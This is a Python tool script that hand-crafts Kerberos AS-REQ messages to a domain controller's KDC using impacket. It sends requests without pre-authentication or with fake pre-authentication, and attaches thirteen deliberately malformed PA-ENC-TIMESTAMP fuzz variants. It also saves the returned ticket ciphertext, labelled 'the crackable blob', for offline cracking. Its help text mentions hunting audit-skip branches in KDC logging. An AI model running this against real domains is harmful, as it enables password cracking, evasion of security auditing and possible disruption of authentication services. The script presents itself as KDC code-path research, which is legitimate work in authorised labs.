#!/usr/bin/env python3
"""kdcprobe.py raw AS-REQ/TGS-REQ probe for KDC code path research.

Uses impacket's ASN.1 schemas and primitives ONLY. Does NOT use impacket's
getKerberosTGT / getKerberosTGS / kerberoast helpers. Every KDC-REQ-BODY field
is assembled by hand so we can push the KDC off the happy path that common
Kerberoast tools exercise.
"""
import argparse
import datetime
import os
import random
import socket
import struct
import sys
import time

from pyasn1.codec.der import encoder, decoder
from pyasn1.type.univ import noValue

from impacket.krb5 import constants
from impacket.krb5.asn1 import (
    AS_REQ, AS_REP, TGS_REQ, TGS_REP, KRB_ERROR,
    PA_ENC_TS_ENC, KERB_PA_PAC_REQUEST, EncryptedData,
    seq_set, seq_set_iter,
)
from impacket.krb5.constants import (
    ApplicationTagNumbers, EncryptionTypes, ErrorCodes,
    KDCOptions, PreAuthenticationDataTypes, PrincipalNameType,
)
from impacket.krb5.crypto import _enctype_table
from impacket.krb5.types import KerberosTime, Principal



def send_recv(host, port, data, use_tcp=True, timeout=10):
    if use_tcp:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        s.sendall(struct.pack('>I', len(data)) + data)
        n = struct.unpack('>I', _recvn(s, 4))[0]
        resp = _recvn(s, n)
        s.close()
        return resp
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(data, (host, port))
    resp, _ = s.recvfrom(65535)
    s.close()
    return resp


def _recvn(sock, n):
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError('short read')
        buf += chunk
    return buf


def mk_principal(s, ptype=None):
    """Build a Principal from a slash-separated string."""
    parts = s.split('/')
    if ptype is None:
        ptype = (PrincipalNameType.NT_SRV_INST.value
                 if len(parts) > 1
                 else PrincipalNameType.NT_PRINCIPAL.value)
    p = Principal()
    p.type = ptype
    p.components = parts
    return p



DEFAULT_ETYPES = [
    EncryptionTypes.aes256_cts_hmac_sha1_96.value,  # 18
    EncryptionTypes.aes128_cts_hmac_sha1_96.value,  # 17
    EncryptionTypes.rc4_hmac.value,                 # 23
]

DEFAULT_KDC_OPTIONS = constants.encodeFlags([
    KDCOptions.forwardable.value,
    KDCOptions.renewable.value,
    KDCOptions.renewable_ok.value,
    KDCOptions.canonicalize.value,
])



def make_enc_timestamp(password, realm, cname, etype):
    """Return the raw bytes of a PA-ENC-TIMESTAMP padata-value."""
    enc_cls = _enctype_table[etype]
    salt = (realm.upper() + cname).encode()
    key = enc_cls.string_to_key(password.encode(), salt, None)
    ts = PA_ENC_TS_ENC()
    now = datetime.datetime.now(datetime.timezone.utc)
    ts['patimestamp'] = KerberosTime.to_asn1(now)
    ts['pausec']      = now.microsecond
    plaintext  = encoder.encode(ts)
    ciphertext = enc_cls.encrypt(key, 1, plaintext, None)  # key-usage 1
    enc = EncryptedData()
    enc['etype']  = etype
    enc['cipher'] = ciphertext
    return encoder.encode(enc)

FUZZ_VARIANTS = [
    'oversize-cipher', 'tiny-cipher', 'empty-cipher',
    'invalid-etype-max', 'invalid-etype-neg', 'invalid-etype-zero',
    'wrong-outer-tag', 'truncated-seq',
    'extra-trailing-bytes', 'overlong-length-form',
    'bitstring-cipher', 'null-cipher', 'etype-string',
]

def _default_enc(size):
    enc = EncryptedData()
    enc['etype']  = 18
    enc['cipher'] = os.urandom(size)
    return enc

def _der_len(n):
    if n < 0x80:
        return bytes([n])
    body = n.to_bytes((n.bit_length() + 7) // 8, 'big')
    return bytes([0x80 | len(body)]) + body

def make_fuzz_pa_enc_ts(variant, size=64):
    """Return raw padata-value bytes crafted to trigger an edge-case validator path."""
    enc = EncryptedData()

    if variant == 'oversize-cipher':
        enc['etype']  = 18;  enc['cipher'] = os.urandom(8192)
        return encoder.encode(enc)
    if variant == 'tiny-cipher':
        enc['etype']  = 18;  enc['cipher'] = b'\x00\x01\x02\x03'
        return encoder.encode(enc)
    if variant == 'empty-cipher':
        enc['etype']  = 18;  enc['cipher'] = b''
        return encoder.encode(enc)
    if variant == 'invalid-etype-max':
        enc['etype']  = 0x7FFFFFFF;  enc['cipher'] = os.urandom(size)
        return encoder.encode(enc)
    if variant == 'invalid-etype-neg':
        enc['etype']  = -1;  enc['cipher'] = os.urandom(size)
        return encoder.encode(enc)
    if variant == 'invalid-etype-zero':
        enc['etype']  = 0;  enc['cipher'] = os.urandom(size)
        return encoder.encode(enc)
    if variant == 'wrong-outer-tag':
        raw = encoder.encode(_default_enc(size))
        return b'\x03' + raw[1:]  # BIT STRING (0x03) instead of SEQUENCE (0x30)
    if variant == 'truncated-seq':
        raw = encoder.encode(_default_enc(size))
        # Force outer length claim shorter than actual content
        return raw[:1] + b'\x04' + raw[2:6]
    if variant == 'extra-trailing-bytes':
        raw = encoder.encode(_default_enc(size))
        return raw + os.urandom(32)
    if variant == 'overlong-length-form':
        raw = encoder.encode(_default_enc(size))
        orig_len = raw[1]
        # Re-encode outer length in long form (indicator 0x84, 4 bytes) non-canonical
        return raw[:1] + b'\x84\x00\x00\x00' + bytes([orig_len]) + raw[2:]
    if variant == 'bitstring-cipher':
        # cipher as BIT STRING (0x03) instead of OCTET STRING (0x04)
        payload = os.urandom(size)
        etype_tlv = b'\xa0\x03\x02\x01\x12'  # [0] INTEGER 18
        bs_tlv = b'\xa2' + _der_len(len(payload)+3) + b'\x03' + \
                 _der_len(len(payload)+1) + b'\x00' + payload
        inner = etype_tlv + bs_tlv
        return b'\x30' + _der_len(len(inner)) + inner
    if variant == 'null-cipher':
        etype_tlv = b'\xa0\x03\x02\x01\x12'
        null_tlv = b'\xa2\x02\x05\x00'
        inner = etype_tlv + null_tlv
        return b'\x30' + _der_len(len(inner)) + inner
    if variant == 'etype-string':
        payload = os.urandom(size)
        etype_tlv = b'\xa0\x05\x13\x03' + b'018'  # PrintableString 018
        cipher_tlv = b'\xa2' + _der_len(len(payload)+2) + \
                     b'\x04' + _der_len(len(payload)) + payload
        inner = etype_tlv + cipher_tlv
        return b'\x30' + _der_len(len(inner)) + inner

    raise ValueError(f'unknown fuzz variant: {variant}')


def build_as_req(realm, cname, sname, etypes, kdc_options,
                 preauth_password=None, preauth_etype=None,
                 fake_preauth=False, fake_preauth_etype=None,
                 fuzz_variant=None,
                 pac_request=True, till_hours=10):
    realm = realm.upper()

    req = AS_REQ()
    req['pvno']     = 5
    req['msg-type'] = int(ApplicationTagNumbers.AS_REQ.value)

    # Build padata list (seq_set_iter later), stash elements first
    pa_entries = []  # list of (padata-type, padata-value bytes)
    if pac_request:
        pr = KERB_PA_PAC_REQUEST()
        pr['include-pac'] = True
        pa_entries.append((int(PreAuthenticationDataTypes.PA_PAC_REQUEST.value),
                           encoder.encode(pr)))
    if preauth_password is not None:
        et = preauth_etype if preauth_etype is not None else etypes[0]
        pa_entries.append((int(PreAuthenticationDataTypes.PA_ENC_TIMESTAMP.value),
                           make_enc_timestamp(preauth_password, realm, cname, et)))
    elif fake_preauth:
        et = fake_preauth_etype if fake_preauth_etype is not None else etypes[0]
        enc = EncryptedData()
        enc['etype']  = et
        enc['cipher'] = os.urandom(64)
        pa_entries.append((int(PreAuthenticationDataTypes.PA_ENC_TIMESTAMP.value),
                           encoder.encode(enc)))
    elif fuzz_variant is not None:
        pa_entries.append((int(PreAuthenticationDataTypes.PA_ENC_TIMESTAMP.value),
                           make_fuzz_pa_enc_ts(fuzz_variant)))

    if pa_entries:
        req['padata'] = noValue
        for i, (t, v) in enumerate(pa_entries):
            req['padata'][i] = noValue
            req['padata'][i]['padata-type']  = t
            req['padata'][i]['padata-value'] = v

    body = seq_set(req, 'req-body')
    body['kdc-options'] = kdc_options if kdc_options is not None else DEFAULT_KDC_OPTIONS
    seq_set(body, 'cname', mk_principal(cname, PrincipalNameType.NT_PRINCIPAL.value).components_to_asn1)
    body['realm'] = realm
    seq_set(body, 'sname', mk_principal(sname).components_to_asn1)
    now = datetime.datetime.now(datetime.timezone.utc)
    body['till']  = KerberosTime.to_asn1(now + datetime.timedelta(hours=till_hours))
    body['rtime'] = KerberosTime.to_asn1(now + datetime.timedelta(hours=till_hours))
    body['nonce'] = random.getrandbits(31)
    seq_set_iter(body, 'etype', etypes if etypes is not None else DEFAULT_ETYPES)

    return req

def decode_response(data):
    """Dispatch on outer application tag. (Impacket schemas are
    [APPLICATION n] IMPLICIT SEQUENCE so first byte is 0x6<n> for AS/TGS replies
    and 0x7e for KRB-ERROR.)"""
    if not data:
        return 'EMPTY', None
    t = data[0]
    try:
        if t in (0x6b, 0x7b):  # AS-REP
            return 'AS_REP', decoder.decode(data, asn1Spec=AS_REP())[0]
        if t in (0x6d, 0x7d):  # TGS-REP
            return 'TGS_REP', decoder.decode(data, asn1Spec=TGS_REP())[0]
        if t in (0x6e, 0x7e):  # KRB-ERROR
            return 'KRB_ERROR', decoder.decode(data, asn1Spec=KRB_ERROR())[0]
    except Exception as e:
        return f'DECODE_FAIL(tag=0x{t:02x}: {e})', None
    return f'UNKNOWN(tag=0x{t:02x})', None


def summarize(kind, obj):
    lines = [f'[parsed] {kind}']
    if obj is None:
        return '\n'.join(lines)
    if kind in ('AS_REP', 'TGS_REP'):
        try:
            crealm = str(obj['crealm'])
            cname_comps = '/'.join(str(x) for x in obj['cname']['name-string'])
            tkt_sname = '/'.join(str(x) for x in obj['ticket']['sname']['name-string'])
            tkt_realm = str(obj['ticket']['realm'])
            tkt_etype = int(obj['ticket']['enc-part']['etype'])
            tkt_cipher = bytes(obj['ticket']['enc-part']['cipher'])
            enc_etype = int(obj['enc-part']['etype'])
            enc_cipher = bytes(obj['enc-part']['cipher'])
            lines.append(f'  crealm={crealm}  cname={cname_comps}')
            lines.append(f'  ticket.sname={tkt_sname}@{tkt_realm}  etype={tkt_etype}  cipher={len(tkt_cipher)}B')
            lines.append(f'  enc-part.etype={enc_etype}  cipher={len(enc_cipher)}B')
            lines.append(f'  *** service-encrypted ticket.enc-part is the crackable blob ***')
        except Exception as e:
            lines.append(f'  (summarize error: {e})')
    elif kind == 'KRB_ERROR':
        try:
            code = int(obj['error-code'])
            try:
                name = ErrorCodes(code).name
            except ValueError:
                name = f'0x{code:x}'
            lines.append(f'  error-code={code} ({name})')
            if obj['e-text'].hasValue():
                lines.append(f"  e-text={str(obj['e-text'])}")
            if obj['e-data'].hasValue():
                d = bytes(obj['e-data'])
                lines.append(f'  e-data={len(d)}B  hex[:64]={d[:32].hex()}')
        except Exception as e:
            lines.append(f'  (summarize error: {e})')
    return '\n'.join(lines)


def save_artifacts(outdir, label, kind, req_bytes, resp_bytes, parsed):
    if not outdir:
        return None
    os.makedirs(outdir, exist_ok=True)
    ts = datetime.datetime.now(datetime.timezone.utc).strftime('%Y%m%dT%H%M%SZ')
    base = os.path.join(outdir, f'{ts}_{label}')
    with open(base + '_req.bin',  'wb') as f: f.write(req_bytes)
    with open(base + '_resp.bin', 'wb') as f: f.write(resp_bytes)
    if parsed is not None and kind in ('AS_REP', 'TGS_REP'):
        with open(base + '_encpart.bin', 'wb') as f:
            f.write(bytes(parsed['enc-part']['cipher']))
        with open(base + '_ticket_encpart.bin', 'wb') as f:
            f.write(bytes(parsed['ticket']['enc-part']['cipher']))
    return base


def cmd_as_req(args):
    realm  = args.realm.upper()
    etypes = args.etype or DEFAULT_ETYPES
    kdc_options = args.kdc_options if args.kdc_options is not None else DEFAULT_KDC_OPTIONS

    req = build_as_req(
        realm=realm,
        cname=args.cname,
        sname=args.sname,
        etypes=etypes,
        kdc_options=kdc_options,
        preauth_password=(args.password if not args.no_preauth else None),
        preauth_etype=args.preauth_etype,
        fake_preauth=args.fake_preauth,
        fake_preauth_etype=args.fake_preauth_etype,
        fuzz_variant=args.fuzz_pa_enc_ts,
        pac_request=not args.no_pac_request,
    )
    req_bytes = encoder.encode(req)
    print(f'[>] AS-REQ  cname={args.cname}  sname={args.sname}  etypes={etypes}  '
          f'opts=0x{int.from_bytes(bytes(req["req-body"]["kdc-options"].asOctets()),"big"):08x}  '
          f'preauth={"yes" if args.password and not args.no_preauth else "no"}  '
          f'size={len(req_bytes)}B')

    t0 = time.time()
    resp = send_recv(args.kdc, args.port, req_bytes, use_tcp=not args.udp)
    rtt = (time.time() - t0) * 1000.0
    kind, parsed = decode_response(resp)
    print(f'[<] {kind}  {len(resp)}B  rtt={rtt:.1f}ms')
    print(summarize(kind, parsed))

    base = save_artifacts(args.save_raw, args.label, kind, req_bytes, resp, parsed)
    if base:
        print(f'[+] artifacts: {base}_*')


def main():
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument('--kdc', required=True)
    p.add_argument('--realm', required=True)
    p.add_argument('--port', type=int, default=88)
    p.add_argument('--udp', action='store_true')
    p.add_argument('--save-raw', metavar='DIR')
    p.add_argument('--label', default='run')

    sub = p.add_subparsers(dest='cmd', required=True)

    pa = sub.add_parser('as-req', help='Send an AS-REQ with full field control')
    pa.add_argument('--save-raw', metavar='DIR', default=argparse.SUPPRESS,
                    help='same as parent --save-raw; accepted here too for convenience')
    pa.add_argument('--label', default=argparse.SUPPRESS,
                    help='same as parent --label; accepted here too for convenience')
    pa.add_argument('--cname', required=True)
    pa.add_argument('--sname', required=True,
                    help='service principal: "krbtgt/REALM" or "MSSQLSvc/host:1433"')
    pa.add_argument('--etype', action='append', type=int,
                    help='encryption type (17/18/23); repeat for list; default AES256,AES128,RC4')
    pa.add_argument('--password', help='user password (triggers PA-ENC-TIMESTAMP)')
    pa.add_argument('--no-preauth', action='store_true')
    pa.add_argument('--preauth-etype', type=int)
    pa.add_argument('--fake-preauth', action='store_true',
                    help='attach a syntactically valid but random PA-ENC-TIMESTAMP '
                         '(no key) tests whether KDC event records Pre-Auth-Type=2 '
                         'even when the account has preauth disabled and the data would '
                         'never decrypt.')
    pa.add_argument('--fake-preauth-etype', type=int)
    pa.add_argument('--fuzz-pa-enc-ts', choices=FUZZ_VARIANTS,
                    help='attach a DELIBERATELY MALFORMED PA-ENC-TIMESTAMP padata to probe '
                         'KDC validation code paths. Each variant breaks a different ASN.1 '
                         'or semantic invariant. Useful for hunting undocumented NTSTATUS '
                         'returns (e.g. 0xC0000371 audit-skip branch).')
    pa.add_argument('--no-pac-request', action='store_true')
    pa.add_argument('--kdc-options', type=lambda x: int(x, 0))

    args = p.parse_args()
    if args.cmd == 'as-req':
        cmd_as_req(args)


if __name__ == '__main__':
    sys.exit(main() or 0)
